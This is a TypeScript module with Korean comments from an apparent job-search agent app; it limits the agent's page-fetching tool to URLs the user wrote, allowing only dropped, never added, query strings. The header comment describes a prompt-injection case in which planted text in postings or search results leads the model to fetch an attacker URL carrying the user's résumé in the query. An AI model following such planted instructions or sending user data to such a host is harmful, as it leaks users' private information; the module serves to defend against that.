/**
 * 사용자가 준 주소인가 (에이전트 도구용)
 * ------------------------------------------------------------------
 * `fetch_posting` 은 모델이 고른 주소로 서버가 요청을 보냅니다. 그런데 모델이 읽는 공고 본문과 검색
 * 결과는 남이 쓴 글입니다. 그 안에 심긴 지시가 통하면 모델이 `https://공격자/?d=<이력서 내용>` 을
 * 읽게 만들 수 있고, 사용자가 아무것도 누르지 않아도 서버가 그 주소를 엽니다(이 앱이 CSP 로 막아 둔
 * 이미지 유출과 같은 통로가 서버 쪽에 생깁니다).
 *
 * 그래서 도구는 사용자가 이 대화에 직접 적은 주소만 읽습니다. 모델은 그 주소에서 쿼리를 뗄 수는
 * 있어도(추적 꼬리표를 떼는 일은 흔합니다) 보탤 수는 없습니다.
 *
 * 화면의 버튼 · 양식이 보내는 작업(`body.task`)의 주소는 사용자가 넣거나 누른 것이라 이 검사와
 * 무관합니다. 순수 모듈입니다.
 */

/** 글 속의 주소. 공백 · 꺾쇠 · 따옴표에서 끊습니다 */
const URL_IN_TEXT = /https?:\/\/[^\s<>"'`\\^{}|]+/gi;
/** 주소 끝에 붙어 온 문장 부호 ("... 봐줘: https://a.com/jobs/1." 의 마침표) */
const TRAILING_PUNCTUATION = /[.,;:!?)\]}]+$/;

/** 한 요청에서 모으는 주소 수 상한 (메시지 합계 상한이 따로 있어 여유 값입니다) */
const MAX_URLS = 40;

/**
 * 글에서 주소를 모은다. 끝의 문장 부호는 뗀 것과 안 뗀 것을 둘 다 남깁니다
 * (`.../Foo_(bar)` 처럼 괄호로 끝나는 진짜 주소가 있습니다).
 */
export function extractUrls(text: string, max = MAX_URLS): string[] {
  const out = new Set<string>();
  for (const match of text.matchAll(URL_IN_TEXT)) {
    const raw = match[0];
    out.add(raw);
    const trimmed = raw.replace(TRAILING_PUNCTUATION, '');
    if (trimmed) out.add(trimmed);
    if (out.size >= max) break;
  }
  return [...out].slice(0, max);
}

interface UrlKey {
  /** 호스트 + 경로. http 로 적은 주소를 https 로 올리는 것은 데이터를 보태지 않으므로 스킴은 보지 않습니다 */
  base: string;
  search: string;
}

function keyOf(raw: string): UrlKey | null {
  let url: URL;
  try {
    url = new URL(raw.trim());
  } catch {
    return null;
  }
  if (url.protocol !== 'https:' && url.protocol !== 'http:') return null;
  // 사용자 정보(user:pass@)가 든 주소는 같은 주소로 치지 않습니다
  if (url.username || url.password) return null;
  return { base: `${url.host.toLowerCase()}${url.pathname.replace(/\/+$/, '')}`, search: url.search };
}

/**
 * 모델이 읽겠다고 한 주소가 사용자가 적은 주소인가.
 * 호스트와 경로가 같아야 하고, 쿼리는 비었거나 사용자가 적은 그대로여야 합니다.
 */
export function isUserProvidedUrl(raw: string, userUrls: readonly string[]): boolean {
  const want = keyOf(raw);
  if (!want) return false;
  return userUrls.some((candidate) => {
    const have = keyOf(candidate);
    return !!have && have.base === want.base && (want.search === '' || want.search === have.search);
  });
}
